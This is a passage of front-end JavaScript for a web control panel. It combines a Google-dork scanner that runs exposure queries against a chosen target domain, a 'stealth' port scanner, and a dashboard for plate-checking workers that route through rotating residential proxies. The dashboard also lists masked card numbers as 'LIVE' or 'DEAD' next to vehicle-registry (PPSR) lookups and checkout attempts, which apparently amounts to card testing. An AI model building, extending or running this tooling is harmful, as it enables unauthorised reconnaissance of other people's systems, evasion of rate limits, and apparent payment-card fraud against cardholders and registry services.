              <svg width="18" height="18" fill="none" stroke="currentColor" stroke-width="1.5" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" d="M15.75 17.25v3.375c0 .621-.504 1.125-1.125 1.125h-9.75a1.125 1.125 0 01-1.125-1.125V7.875c0-.621.504-1.125 1.125-1.125H6.75a9.06 9.06 0 011.5.124m7.5 10.376A8.965 8.965 0 0012 12.75a8.965 8.965 0 00-3.75 3.375m7.5 0.002H18a2.25 2.25 0 002.25-2.25V5.25A2.25 2.25 0 0018 3H6a2.25 2.25 0 00-2.25 2.25v1.365m14.25 9.635V5.25a.75.75 0 00-.75-.75H6.75a.75.75 0 00-.75.75v10.875c0 .414.336.75.75.75h10.5a.75.75 0 00.75-.75z"/></svg>
            </button>
          </div>
          <div style="display: flex; gap: 8px;" onclick="event.stopPropagation()">
            <button class="btn btn-secondary btn-sm" style="padding: 6px 12px; font-size: 0.8rem; width: auto;" onclick="loadDorkIntoBuilder('${item.id}')">Use Builder</button>
            <button class="btn btn-primary btn-sm" style="padding: 6px 12px; font-size: 0.8rem; width: auto;" onclick="directLaunchDork('${item.id}')">Direct Search</button>
            <button class="btn btn-secondary btn-sm" style="padding: 6px 12px; font-size: 0.8rem; width: auto;" onclick="openDorkDetailDrawer('${item.id}')">Details</button>
          </div>
        `;
        card.style.cursor = 'pointer';
        card.onclick = () => openDorkDetailDrawer(item.id);
        container.appendChild(card);
      });
    }

    window.loadDorkIntoBuilder = function(dorkId) {
      const fullLib = window.getFullDorkLibrary();
      const dork = fullLib.find(d => d.id === dorkId);
      if (!dork) return;
      switchDorkTab('dork-builder');
      const bCustom = document.getElementById('build-custom');
      if (bCustom) bCustom.value = dork.query;
      window.updateDorkBuilder();
    };

    window.directLaunchDork = function(dorkId) {
      const fullLib = window.getFullDorkLibrary();
      const dork = fullLib.find(d => d.id === dorkId);
      if (!dork) return;
      const target = document.getElementById('target-domain')?.value.trim() || '';
      let query = dork.query;
      if (target) {
        query = `site:${target} ${query}`;
      }
      const searchUrl = `https://www.google.com/search?q=${encodeURIComponent(query)}`;
      window.open(searchUrl, '_blank');
    };

    // Dashboard Category Filter
    let selectedDorkDashboardCategory = 'All';
    function initializeDorkDashboardFilters() {
      const fullLib = window.getFullDorkLibrary();
      if (fullLib.length === 0) return;
      const categories = [...new Set(fullLib.map(item => item.category))];
      const filtersContainer = document.getElementById('dashboard-filters');
      if (!filtersContainer) return;
      filtersContainer.innerHTML = '<div class="filter-badge active" onclick="filterDorkDashboardCat(\'All\')">All</div>';
      categories.forEach(cat => {
        const badge = document.createElement('div');
        badge.className = 'filter-badge';
        badge.innerText = cat;
        badge.onclick = () => filterDorkDashboardCat(cat);
        filtersContainer.appendChild(badge);
      });
    }

    window.filterDorkDashboardCat = function(cat) {
      selectedDorkDashboardCategory = cat;
      document.querySelectorAll('#dashboard-filters .filter-badge').forEach(b => {
        if (b.innerText === cat) b.classList.add('active');
        else b.classList.remove('active');
      });
      renderDorkResultsTable();
    };

    // Sequential manual window opening helper
    window.launchAllDorks = async function() {
      const target = document.getElementById('target-domain')?.value.trim() || '';
      if (!target) {
        showToast("Please specify a Target Domain first!", '⚠️');
        return;
      }
      
      const fullLib = window.getFullDorkLibrary();
      if (fullLib.length === 0) return;

      const confirmLaunch = confirm(`This will open ${fullLib.length} Google search tabs in sequence. Please verify that pop-ups are allowed for this site. Continue?`);
      if (!confirmLaunch) return;

      showToast(`Launching ${fullLib.length} tabs...`, '🌐');
      window.logDorkMessage(`Initiating sequential search launcher for target domain: ${target}`, 'info');

      for (let i = 0; i < fullLib.length; i++) {
        const dork = fullLib[i];
        const query = `site:${target} ${dork.query}`;
        const searchUrl = `https://www.google.com/search?q=${encodeURIComponent(query)}`;
        
        window.open(searchUrl, '_blank');
        window.logDorkMessage(`Opened Tab ${i+1}/${fullLib.length} for query: ${dork.title}`, 'success');
        
        if (i < fullLib.length - 1) {
          await new Promise(resolve => setTimeout(resolve, dorkAppState.delay));
        }
      }
      window.logDorkMessage(`Sequential launch finished! ${fullLib.length} search tabs generated.`, 'success');
    };

    // Scanning Engine Workflow
    window.toggleDorkScan = async function() {
      if (dorkAppState.isScanning) {
        dorkAppState.isScanning = false;
        const btn = document.getElementById('start-scan-btn');
        if (btn) btn.innerText = 'Start Footprint Scan';
        const progress = document.getElementById('scan-progress-label');
        if (progress) progress.innerText = 'Scan Stopped';
        const loader = document.getElementById('radar-loader');
        if (loader) loader.style.display = 'none';
        const results = document.getElementById('results-table-container');
        if (results) results.style.display = 'block';
        
        window.logDorkMessage("Footprint scan aborted by user.", 'error');
        return;
      }

      const target = document.getElementById('target-domain')?.value.trim() || '';
      if (!target) {
        showToast("Please specify a Target Domain first!", '⚠️');
        return;
      }

      const fullLib = window.getFullDorkLibrary();
      if (fullLib.length === 0) return;

      dorkAppState.targetDomain = target;
      dorkAppState.isScanning = true;
      dorkAppState.scanResults = [];
      
      const btn = document.getElementById('start-scan-btn');
      if (btn) btn.innerText = 'Stop Scan';
      const loader = document.getElementById('radar-loader');
      if (loader) loader.style.display = 'flex';
      const resultsContainer = document.getElementById('results-table-container');
      if (resultsContainer) resultsContainer.style.display = 'none';
      const progressLabel = document.getElementById('scan-progress-label');
      if (progressLabel) progressLabel.innerText = 'Initializing modules...';
      
      window.logDorkMessage(`Starting AutoDork scan against: ${target}`, 'info');
      window.logDorkMessage(`Vulnerability templates loaded: ${fullLib.length}`, 'info');

      const statAlerts = document.getElementById('stat-alerts');
      if (statAlerts) statAlerts.innerText = '0';

      for (let i = 0; i < fullLib.length; i++) {
        if (!dorkAppState.isScanning) break;

        const dork = fullLib[i];
        const progressText = `Running module ${i+1}/${fullLib.length}: ${dork.title}`;
        if (progressLabel) progressLabel.innerText = progressText;
        window.logDorkMessage(progressText, 'info');
        
        let resultNode = {
          id: dork.id,
          title: dork.title,
          category: dork.category,
          severity: dork.severity,
          query: `site:${target} ${dork.query}`,
          description: dork.description,
          status: 'Unknown',
          details: '',
          resultsCount: 0,
          timestamp: new Date().toLocaleTimeString()
        };

        if (dorkAppState.apiKey && dorkAppState.cx) {
          try {
            const url = `https://www.googleapis.com/customsearch/v1?q=${encodeURIComponent(resultNode.query)}&key=${dorkAppState.apiKey}&cx=${dorkAppState.cx}`;
            const response = await fetch(url);
            const data = await response.json();
            
            if (data.items && data.items.length > 0) {
              resultNode.status = 'Vulnerable';
              resultNode.resultsCount = data.items.length;
              resultNode.details = data.items.map(item => `<a href="${item.link}" target="_blank" style="color: var(--accent-primary); word-break: break-all;">${item.title}</a>`).join('<br>');
              window.logDorkMessage(`ALERT: Detected vulnerability in ${dork.title} (${data.items.length} links)`, 'warning');
            } else {
              resultNode.status = 'Secure';
              resultNode.details = 'No indexes detected on search engine.';
              window.logDorkMessage(`Clean: No findings for ${dork.title}`, 'success');
            }
          } catch (err) {
            resultNode.status = 'Error';
            resultNode.details = `API fetch failed: ${err.message}`;
            window.logDorkMessage(`API Error running ${dork.title}: ${err.message}`, 'error');
          }
        } else {
          // Manual Verification Fallback
          await new Promise(r => setTimeout(r, 600)); // Simulate delay
          resultNode.status = 'Requires Verification';
          resultNode.details = 'Live scan requires Google CSE credentials. Click execute launcher button to open Google manually.';
          window.logDorkMessage(`Verification required: ${dork.title} (needs manual inspection)`, 'warning');
        }

        dorkAppState.scanResults.push(resultNode);
        updateDorkStatsAndCharts();
      }

      dorkAppState.isScanning = false;
      const startBtn = document.getElementById('start-scan-btn');
      if (startBtn) startBtn.innerText = 'Start Footprint Scan';
      if (progressLabel) progressLabel.innerText = 'Scan Complete';
      if (loader) loader.style.display = 'none';
      if (resultsContainer) resultsContainer.style.display = 'block';

      window.logDorkMessage("Footprint scan complete!", 'success');
      renderDorkResultsTable();
    };

    function updateDorkStatsAndCharts() {
      const alertsCount = dorkAppState.scanResults.filter(r => 
        (r.status === 'Vulnerable' || r.status === 'Requires Verification') && 
        (r.severity === 'High' || r.severity === 'Critical')
      ).length;

      const statAlerts = document.getElementById('stat-alerts');
      if (statAlerts) statAlerts.innerText = alertsCount;
      
      updateDorkCharts();
    }

    function renderDorkResultsTable() {
      const tbody = document.getElementById('results-tbody');
      if (!tbody) return;
      tbody.innerHTML = '';

      const filtered = dorkAppState.scanResults.filter(r => 
        selectedDorkDashboardCategory === 'All' || r.category === selectedDorkDashboardCategory
      );

      if (filtered.length === 0) {
        tbody.innerHTML = `
          <tr>
            <td colspan="4" style="text-align: center; color: var(--text-secondary);">
              No execution logs match the selected filter.
            </td>
          </tr>
        `;
        return;
      }

      filtered.forEach(r => {
        const tr = document.createElement('tr');
        tr.style.cursor = 'pointer';
        tr.onclick = (e) => {
          if (e.target.tagName !== 'BUTTON') {
            openDorkDetailDrawer(r.id);
          }
        };

        let statusHtml = '';
        if (r.status === 'Vulnerable') {
          statusHtml = `<span style="color: var(--severity-critical); font-weight: 700;">⚠️ Detected (${r.resultsCount})</span>`;
        } else if (r.status === 'Secure') {
          statusHtml = `<span style="color: var(--accent-success); font-weight: 700;">✅ Clean</span>`;
        } else if (r.status === 'Error') {
          statusHtml = `<span style="color: var(--severity-low); font-weight: 700;">❌ API Error</span>`;
        } else {
          const targetQuery = encodeURIComponent(r.query);
          statusHtml = `<button class="btn btn-secondary btn-sm" style="padding: 4px 8px; font-size: 0.75rem; width: auto;" onclick="window.open('https://www.google.com/search?q=${targetQuery}', '_blank')">Launch Search</button>`;
        }

        tr.innerHTML = `
          <td style="font-weight: 600; color: #fff;">${r.title}</td>
          <td><span style="font-size: 0.85rem; color: var(--text-secondary);">${r.category}</span></td>
          <td><span class="severity-badge ${r.severity.toLowerCase()}">${r.severity}</span></td>
          <td>${statusHtml}</td>
        `;
        tbody.appendChild(tr);
      });
    }

    // Side Drawer Detail Inspection
    function openDorkDetailDrawer(dorkId) {
      const fullLib = window.getFullDorkLibrary();
      const r = dorkAppState.scanResults.find(res => res.id === dorkId) || fullLib.find(d => d.id === dorkId);
      if (!r) return;

      const target = document.getElementById('target-domain')?.value.trim() || 'example.com';
      const query = r.query || `site:${target} ${r.query}`;

      const dTitle = document.getElementById('drawer-title');
      const dCategory = document.getElementById('drawer-category');
      const dSeverity = document.getElementById('drawer-severity');
      const dDesc = document.getElementById('drawer-desc');
      const dQuery = document.getElementById('drawer-query');
      
      if (dTitle) dTitle.innerText = r.title;
      if (dCategory) dCategory.innerText = r.category;
      
      if (dSeverity) {
          dSeverity.className = `severity-badge ${r.severity.toLowerCase()}`;
          dSeverity.innerText = r.severity;
      }

      if (dDesc) {
          if (r.details) {
            dDesc.innerHTML = `<strong>Description:</strong> ${r.description || ''}<br><br><strong>Scan Output:</strong><br>${r.details}`;
          } else {
            dDesc.innerHTML = r.description || 'No further description details.';
          }
      }

      if (dQuery) dQuery.innerText = query;
      
      const launchBtn = document.getElementById('drawer-launch-btn');
      if (launchBtn) {
          launchBtn.onclick = () => {
            window.open(`https://www.google.com/search?q=${encodeURIComponent(query)}`, '_blank');
          };
      }

      window.toggleDorkDrawer(true);
    }

    window.toggleDorkDrawer = function(open) {
      const drawer = document.getElementById('detail-drawer');
      if (!drawer) return;
      if (open) {
        drawer.classList.add('open');
      } else {
        drawer.classList.remove('open');
      }
    };

    // Chart Render Implementation
    function renderDorkCharts() {
      const riskChartEl = document.getElementById('riskChart');
      if (!riskChartEl) return;
      const ctx = riskChartEl.getContext('2d');
      if (typeof Chart === 'undefined') return;
      
      dorkAppState.charts.risk = new Chart(ctx, {
        type: 'doughnut',
        data: {
          labels: ['Critical', 'High', 'Medium', 'Low'],
          datasets: [{
            data: [0, 0, 0, 0],
            backgroundColor: [
              '#ef4444', // critical
              '#f97316', // high
              '#eab308', // medium
              '#64748b'  // low
            ],
            borderWidth: 1,
            borderColor: '#131b2e'
          }]
        },
        options: {
          responsive: true,
          maintainAspectRatio: false,
          plugins: {
            legend: {
              position: 'bottom',
              labels: {
                color: '#94a3b8',
                font: {
                  family: 'Outfit'
                }
              }
            }
          }
        }
      });

      updateDorkCharts();
    }

    function updateDorkCharts() {
      if (!dorkAppState.charts.risk) return;
      const fullLib = window.getFullDorkLibrary();
      let counts = { Critical: 0, High: 0, Medium: 0, Low: 0 };
      
      if (dorkAppState.scanResults.length > 0) {
        dorkAppState.scanResults.forEach(r => {
          if (counts[r.severity] !== undefined) {
            if (r.status === 'Vulnerable' || r.status === 'Requires Verification') {
              counts[r.severity]++;
            }
          }
        });
      } else {
        fullLib.forEach(d => {
          if (counts[d.severity] !== undefined) counts[d.severity]++;
        });
      }

      dorkAppState.charts.risk.data.datasets[0].data = [
        counts.Critical,
        counts.High,
        counts.Medium,
        counts.Low
      ];
      dorkAppState.charts.risk.update();
    }

    // Export Utility
    window.exportDorkData = function(format) {
      if (dorkAppState.scanResults.length === 0) {
        showToast("No scan data available to export.", '⚠️');
        return;
      }

      let content = '';
      let filename = `autodork_report_${dorkAppState.targetDomain || 'export'}`;

      if (format === 'json') {
        content = JSON.stringify(dorkAppState.scanResults, null, 2);
        filename += '.json';
      } else if (format === 'csv') {
        let csvRows = ['Module,Category,Severity,Status,Query'];
        dorkAppState.scanResults.forEach(r => {
          csvRows.push(`"${r.title}","${r.category}","${r.severity}","${r.status}","${r.query.replace(/"/g, '""')}"`);
        });
        content = csvRows.join('\n');
        filename += '.csv';
      }

      const blob = new Blob([content], { type: 'text/plain;charset=utf-8;' });
      const url = URL.createObjectURL(blob);
      const link = document.createElement('a');
      link.setAttribute('href', url);
      link.setAttribute('download', filename);
      document.body.appendChild(link);
      link.click();
      document.body.removeChild(link);
    };

    // ═══════════════════════════════════════════════════════════════
    // PORTBEACON — Stealth Scanner Controller
    // ═══════════════════════════════════════════════════════════════

    let beaconState = {
      isScanning: false,
      target: '127.0.0.1',
      portsStr: '21-1000',
      delayMs: 200,
      activeProfile: 'stealthy',
      poller: null,
      radarAngle: 0,
      radarAnimationId: null
    };

    // Radar Canvas Drawing Setup
    const radarCanvas = document.getElementById('radarSweep');
    let radarCtx = null;
    if (radarCanvas) {
      radarCtx = radarCanvas.getContext('2d');
    }

    function drawRadar() {
      if (!radarCtx || !radarCanvas) return;
      const w = radarCanvas.width;
      const h = radarCanvas.height;
      const cx = w / 2;
      const cy = h / 2;
      const r = w / 2 - 10;

      radarCtx.clearRect(0, 0, w, h);

      // Draw radar background circles
      radarCtx.strokeStyle = 'rgba(16, 185, 129, 0.1)';
      radarCtx.lineWidth = 1;
      
      // Concentric circles
      for (let i = 1; i <= 3; i++) {
        radarCtx.beginPath();
        radarCtx.arc(cx, cy, (r / 3) * i, 0, Math.PI * 2);
        radarCtx.stroke();
      }

      // Crosshairs
      radarCtx.beginPath();
      radarCtx.moveTo(cx - r, cy);
      radarCtx.lineTo(cx + r, cy);
      radarCtx.moveTo(cx, cy - r);
      radarCtx.lineTo(cx, cy + r);
      radarCtx.stroke();

      if (beaconState.isScanning) {
        // Draw sweeping sector gradient
        radarCtx.save();
        radarCtx.translate(cx, cy);
        radarCtx.rotate(beaconState.radarAngle);
        
        let grad = radarCtx.createRadialGradient(0, 0, 0, 0, 0, r);
        grad.addColorStop(0, 'rgba(16, 185, 129, 0.3)');
        grad.addColorStop(1, 'rgba(16, 185, 129, 0)');
        
        radarCtx.fillStyle = grad;
        radarCtx.beginPath();
        radarCtx.moveTo(0, 0);
        radarCtx.arc(0, 0, r, -Math.PI / 4, 0);
        radarCtx.lineTo(0, 0);
        radarCtx.fill();
        radarCtx.restore();

        // Increment angle
        beaconState.radarAngle += 0.04;
        if (beaconState.radarAngle >= Math.PI * 2) {
          beaconState.radarAngle = 0;
        }

        beaconState.radarAnimationId = requestAnimationFrame(drawRadar);
      } else {
        // Static sweep line representing standby
        radarCtx.strokeStyle = 'rgba(16, 185, 129, 0.2)';
        radarCtx.beginPath();
        radarCtx.moveTo(cx, cy);
        radarCtx.lineTo(cx + r * Math.cos(Math.PI / 4), cy + r * Math.sin(Math.PI / 4));
        radarCtx.stroke();
        
        if (beaconState.radarAnimationId) {
          cancelAnimationFrame(beaconState.radarAnimationId);
          beaconState.radarAnimationId = null;
        }
      }
    }

    // Initialize Radar view on load
    drawRadar();

    window.selectScanProfile = function(profileName, delay) {
      beaconState.activeProfile = profileName;
      beaconState.delayMs = delay;

      document.querySelectorAll('.scan-profile-selector .profile-card').forEach(card => {
        card.classList.remove('active');
      });
      const activeCard = document.getElementById(`profile-${profileName}`);
      if (activeCard) activeCard.classList.add('active');
    };

    window.togglePortScan = async function() {
      if (beaconState.isScanning) {
        // Stop scan
        await fetch('/api/portbeacon/stop', { method: 'POST' });
        stopBeaconUI();
        showToast("Recon scan stopped.", '🛑');
        return;
      }

      const targetVal = document.getElementById('beacon-target')?.value.trim() || '';
      const portsVal = document.getElementById('beacon-ports')?.value.trim() || '';
      if (!targetVal) {
        showToast("Please enter a target host address.", '⚠️');
        return;
      }

      beaconState.target = targetVal;
      beaconState.portsStr = portsVal;
      
      const res = await fetch('/api/portbeacon/start', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ target: targetVal, ports: portsVal, delay: beaconState.delayMs })
      });
      const data = await res.json();

      if (data.success) {
        // Start Scan UI state
        beaconState.isScanning = true;
        document.getElementById('btn-beacon-toggle').innerText = '🛑 Stop Scan';
        document.getElementById('btn-beacon-toggle').className = 'btn btn-secondary';
        document.getElementById('radar-status-text').textContent = 'SWEEP ACTIVE';
        document.getElementById('radar-status-text').style.color = 'var(--accent-success)';
        
        // Start Canvas drawing and poll status
        drawRadar();
        beaconState.poller = setInterval(pollBeaconStatus, 2000);
        pollBeaconStatus();
        showToast("Stealth scan sweep initiated.", '📡');
      } else {
        showToast("Failed to start scan.", '❌');
      }
    };

    function stopBeaconUI() {
      beaconState.isScanning = false;
      document.getElementById('btn-beacon-toggle').innerText = '🚀 Start Scan';
      document.getElementById('btn-beacon-toggle').className = 'btn btn-primary';
      document.getElementById('radar-status-text').textContent = 'SYSTEM STANDBY';
      document.getElementById('radar-status-text').style.color = 'var(--text-muted)';
      
      if (beaconState.poller) {
        clearInterval(beaconState.poller);
        beaconState.poller = null;
      }
      drawRadar();
    }

    async function pollBeaconStatus() {
      try {
        const res = await fetch('/api/portbeacon/status');
        const data = await res.json();

        if (!data.is_running && beaconState.isScanning) {
          stopBeaconUI();
          showToast("Scan sweep completed successfully.", '✅');
        }

        // Render target and current port mapping status
        if (data.is_running) {
          document.getElementById('radar-status-text').textContent = `SCANNING PORT: ${data.current_port || '...'}`;
        }

        // Populate open ports table
        const tbody = document.getElementById('beacon-tbody');
        if (tbody) {
          const ports = Object.keys(data.open_ports);
          if (ports.length === 0) {
            tbody.innerHTML = `<tr><td colspan="3" style="text-align:center; color:var(--text-muted);">Scanning... No open ports identified yet.</td></tr>`;
          } else {
            tbody.innerHTML = '';
            ports.forEach(port => {
              const tr = document.createElement('tr');
              tr.innerHTML = `
                <td style="font-weight:700; color:#fff;">${port}</td>
                <td><span style="color:var(--accent-success); font-weight:700;">OPEN</span></td>
                <td class="code" style="font-size:0.8rem; color:var(--text-muted);">${data.open_ports[port]}</td>
              `;
              tbody.appendChild(tr);
            });
          }
        }

        // Draw and update active nodes grid mapping
        const gridMap = document.getElementById('beacon-grid-map');
        if (gridMap && data.total_ports > 0) {
          gridMap.innerHTML = '';
          
          // Generate node list (cap display range at 200 nodes for DOM performance)
          const totalNodes = Math.min(200, data.total_ports);
          const step = Math.ceil(data.total_ports / totalNodes);

          for (let i = 0; i < totalNodes; i++) {
            const portIndex = i * step;
            if (portIndex >= data.total_ports) break;
            
            const portNumber = data.ports ? data.ports[portIndex] : 0;
            const node = document.createElement('div');
            node.className = 'port-node';
            node.textContent = portNumber;
            node.title = `Port: ${portNumber}`;

            if (data.open_ports && data.open_ports[portNumber]) {
              node.className = 'port-node open';
            } else if (data.is_running && data.current_port === portNumber) {
              node.className = 'port-node scanning';
            }

            gridMap.appendChild(node);
          }
        }
      } catch (err) {
        console.error("Failed to poll PortBeacon status:", err);
      }
    }

    // ── Keyboard Shortcut: ESC → Home ──
    document.addEventListener('keydown', (e) => {
        if (e.key === 'Escape') navigateTo('home');
    });

    // ═══════════════════════════════════════════════════════════════════════════
    // DASHBOARD MODULE
    // ═══════════════════════════════════════════════════════════════════════════

    let dashPoll = null;

    async function pollDashboard() {
        try {
            // Fetch rego status, proxy zones, CSV preview, PPSR results, and checkout status
            const [regoRes, proxyRes, csvRes, ppsrRes, checkoutRes] = await Promise.all([
                fetch('/api/rego/status').then(r => r.json()),
                fetch('/api/proxy/zones').then(r => r.json()),
                fetch('/api/rego/csv-preview?lines=30').then(r => r.json()),
                fetch('/api/ppsr/results').then(r => r.json()),
                fetch('/api/checkout/status').then(r => r.json())
            ]);

            // Worker stats
            const el = (id) => document.getElementById(id);
            if (el('dash-plates')) el('dash-plates').textContent = regoRes.plates_checked || 0;
            if (el('dash-hits')) el('dash-hits').textContent = regoRes.hits_count || 0;
            if (el('dash-rate')) el('dash-rate').textContent = (regoRes.rate_per_min || 0) + '/min';
            if (el('dash-latency')) el('dash-latency').textContent = (regoRes.avg_latency || 0).toFixed(1) + 's';
            if (el('dash-delay')) el('dash-delay').textContent = parseFloat(regoRes.current_delay || 3).toFixed(1) + 's';
            if (el('dash-pending')) el('dash-pending').textContent = regoRes.pending_queue_size || 0;

            // Progress bar
            const pct = Math.min(100, ((regoRes.plates_checked || 0) / 10000) * 100);
            if (el('dash-progress-bar')) el('dash-progress-bar').style.width = pct + '%';
            if (el('dash-eta')) {
                const eta = regoRes.eta_seconds || 0;
                if (eta > 0 && regoRes.is_running) {
                    const m = Math.floor(eta / 60);
                    const s = Math.floor(eta % 60);
                    el('dash-eta').textContent = 'ETA: ' + m + 'm ' + s + 's';
                } else if (regoRes.plates_checked > 0) {
                    el('dash-eta').textContent = 'ETA: Done';
                } else {
                    el('dash-eta').textContent = 'ETA: —';
                }
            }

            // Workers table
            const workersBody = el('dash-workers-body');
            if (workersBody) {
                const workers = regoRes.workers || {};
                const entries = Object.entries(workers);
                if (entries.length === 0) {
                    workersBody.innerHTML = '<tr><td colspan="4" style="text-align:center; padding:20px; color:var(--text-muted);">No active workers.</td></tr>';
                } else {
                    workersBody.innerHTML = entries.map(([id, w]) => {
                        const statusColor = (w.status || '').includes('HIT') ? 'color:var(--accent-success); font-weight:700;' :
                            (w.status || '').includes('Error') ? 'color:#ff5e62;' : 'color:var(--text-secondary);';
                        return `<tr style="border-bottom:1px solid rgba(255,255,255,0.04);">
                            <td style="padding:8px 16px; color:var(--text-muted);">W${id}</td>
                            <td style="padding:8px 16px; color:var(--accent-primary); font-family:var(--font-family-mono);">${w.plate || '—'}</td>
                            <td style="padding:8px 16px; ${statusColor}">${w.status || 'Idle'}</td>
                            <td style="padding:8px 16px; color:var(--text-muted);">${w.checked || 0}</td>
                        </tr>`;
                    }).join('');
                }
            }

            // Proxy health grid
            const proxyGrid = el('dash-proxy-grid');
            const proxyConfigured = el('dash-proxy-configured');
            const proxyToggle = el('dash-proxy-toggle');

            if (proxyConfigured) {
                proxyConfigured.textContent = proxyRes.configured ? 'Credentials: ✓' : 'Credentials: ✗ (set BRIGHTDATA_USER/PASS)';
                proxyConfigured.style.color = proxyRes.configured ? 'var(--accent-success)' : '#ff5e62';
            }
            if (proxyToggle) {
                proxyToggle.checked = proxyRes.enabled || false;
                proxyToggle.onchange = async function() {
                    try {
                        await fetch('/api/proxy/toggle', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ enabled: proxyToggle.checked })
                        });
                        showToast(proxyToggle.checked ? 'Proxy enabled' : 'Proxy disabled', '🌐');
                    } catch (e) {
                        showToast('Failed to toggle proxy', '⚠️');
                    }
                };
            }

            if (proxyGrid) {
                const zones = proxyRes.zones || [];
                if (zones.length === 0) {
                    proxyGrid.innerHTML = '<div style="padding:16px; text-align:center; color:var(--text-muted);">No proxy zones.</div>';
                } else {
                    proxyGrid.innerHTML = zones.map(z => {
                        const statusColor = z.healthy ? 'var(--accent-success)' : '#ff5e62';
                        const statusText = z.healthy ? 'Healthy' : 'Unhealthy';
                        const latencyText = z.latency > 0 ? z.latency + 'ms' : '—';
                        const lastChecked = z.lastChecked > 0 ? new Date(z.lastChecked).toLocaleTimeString() : 'Never';
                        return `<div style="padding:14px; background:rgba(0,0,0,0.2); border:1px solid ${z.healthy ? 'var(--border-glow)' : 'rgba(255,94,98,0.3)'}; border-radius:10px;">
                            <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:8px;">
                                <span style="font-size:0.9rem; font-weight:600; color:var(--text-main);">${z.label}</span>
                                <span style="font-size:0.75rem; color:${statusColor};">● ${statusText}</span>
                            </div>
                            <div style="font-size:0.78rem; color:var(--text-muted); margin-bottom:4px;">Zone: ${z.id.toUpperCase()} (${z.country})</div>
                            <div style="font-size:0.78rem; color:var(--text-muted); margin-bottom:4px;">Latency: <span style="color:var(--accent-primary);">${latencyText}</span></div>
                            <div style="font-size:0.78rem; color:var(--text-muted); margin-bottom:8px;">Checked: ${lastChecked}</div>
                            <button class="btn-secondary dash-proxy-test" data-zone="${z.id}" style="width:100%; padding:5px 10px; font-size:0.78rem;">Test Zone</button>
                        </div>`;
                    }).join('');

                    // Wire test buttons
                    document.querySelectorAll('.dash-proxy-test').forEach(btn => {
                        btn.onclick = async function() {
                            const zoneId = this.getAttribute('data-zone');
                            this.textContent = 'Testing...';
                            this.disabled = true;
                            try {
                                const res = await fetch('/api/proxy/test', {
                                    method: 'POST',
                                    headers: { 'Content-Type': 'application/json' },
                                    body: JSON.stringify({ zoneId })
                                });
                                const data = await res.json();
                                if (data.healthy) {
                                    showToast(`${zoneId.toUpperCase()}: Healthy (${data.latency}ms) — ${data.geo?.country || '?'}`, '✅');
                                } else {
                                    showToast(`${zoneId.toUpperCase()}: Failed — ${data.error || 'unknown'}`, '❌');
                                }
                                pollDashboard(); // Refresh grid
                            } catch (e) {
                                showToast('Proxy test failed: ' + e.message, '⚠️');
                            }
                            this.textContent = 'Test Zone';
                            this.disabled = false;
                        };
                    });
                }
            }

            // Test All button
            const testAllBtn = el('dash-proxy-test-all');
            if (testAllBtn) {
                testAllBtn.onclick = async function() {
                    const zones = proxyRes.zones || [];
                    this.textContent = 'Testing...';
                    this.disabled = true;
                    for (const z of zones) {
                        try {
                            const res = await fetch('/api/proxy/test', {
                                method: 'POST',
                                headers: { 'Content-Type': 'application/json' },
                                body: JSON.stringify({ zoneId: z.id })
                            });
                            const data = await res.json();
                            if (data.healthy) {
                                showToast(`${z.id.toUpperCase()}: ${data.latency}ms — ${data.geo?.country || '?'}`, '✅');
                            } else {
                                showToast(`${z.id.toUpperCase()}: Failed`, '❌');
                            }
                        } catch (e) {
                            showToast(`${z.id.toUpperCase()}: Error`, '⚠️');
                        }
                    }
                    pollDashboard();
                    this.textContent = 'Test All';
                    this.disabled = false;
                };
            }

            // CSV preview
            const csvBody = el('dash-csv-body');
            const csvTotal = el('dash-csv-total');
            if (csvBody) {
                const rows = csvRes.rows || [];
                if (csvTotal) csvTotal.textContent = (csvRes.total || 0) + ' total rows';
                if (rows.length === 0) {
                    csvBody.innerHTML = '<tr><td colspan="3" style="text-align:center; padding:20px; color:var(--text-muted);">No data.</td></tr>';
                } else {
                    csvBody.innerHTML = rows.reverse().map(r => {
                        const statusColor = (r.status || '').includes('Found') ? 'color:var(--accent-success); font-weight:600;' :
                            (r.status || '').includes('Error') ? 'color:#ff5e62;' : 'color:var(--text-muted);';
                        return `<tr style="border-bottom:1px solid rgba(255,255,255,0.03);">
                            <td style="padding:6px 14px; color:var(--text-muted);">${r.timestamp || ''}</td>
                            <td style="padding:6px 14px; color:var(--accent-primary);">${r.plate || ''}</td>
                            <td style="padding:6px 14px; ${statusColor}">${r.status || ''}</td>
                        </tr>`;
                    }).join('');
                }
            }

            // PPSR Results
            const ppsrBody = el('dash-ppsr-body');
            const ppsrTotal = el('dash-ppsr-total');
            if (ppsrBody) {
                const ppsrResults = Array.isArray(ppsrRes) ? ppsrRes : [];
                if (ppsrTotal) ppsrTotal.textContent = ppsrResults.length + ' results';
                if (ppsrResults.length === 0) {
                    ppsrBody.innerHTML = '<tr><td colspan="4" style="text-align:center; padding:20px; color:var(--text-muted);">No PPSR results.</td></tr>';
                } else {
                    const recent = ppsrResults.slice(-20).reverse();
                    ppsrBody.innerHTML = recent.map(r => {
                        const isLive = r.success;
                        const statusColor = isLive ? 'color:var(--accent-success); font-weight:700;' : 'color:#ff5e62;';
                        const statusText = isLive ? 'LIVE' : 'DEAD';
                        const cardDisplay = r.card_number ? `****${String(r.card_number).slice(-4)}` : '—';
                        const flags = [];
                        if (r.interests) flags.push('Interests');
                        if (r.stolen) flags.push('Stolen');
                        if (r.written_off) flags.push('Written Off');
                        const flagsDisplay = flags.length > 0
                            ? flags.map(f => `<span style="color:#ffa500; font-size:0.75rem;">${f}</span>`).join(' ')
                            : '<span style="color:var(--text-muted); font-size:0.75rem;">—</span>';
                        return `<tr style="border-bottom:1px solid rgba(255,255,255,0.03);">
                            <td style="padding:6px 14px; color:var(--accent-primary);">${r.vin || '—'}</td>
                            <td style="padding:6px 14px; color:var(--text-secondary);">${cardDisplay}</td>
                            <td style="padding:6px 14px; ${statusColor}">${statusText}</td>
                            <td style="padding:6px 14px;">${flagsDisplay}</td>
                        </tr>`;
                    }).join('');
                }
            }

            // WA Checkout Results
            const checkoutBody = el('dash-checkout-body');
            const checkoutTotal = el('dash-checkout-total');
            const checkoutRemaining = el('dash-checkout-remaining');
            if (checkoutBody) {
                const checkoutResults = (checkoutRes.results || []).filter(r => {
                    const s = String(r.status || '').toUpperCase().replace(/\s+/g, '_');
                    return s === 'SUCCESS' || s === 'FAILED' || s === 'SUBMIT_NOT_CONFIRMED';
                });
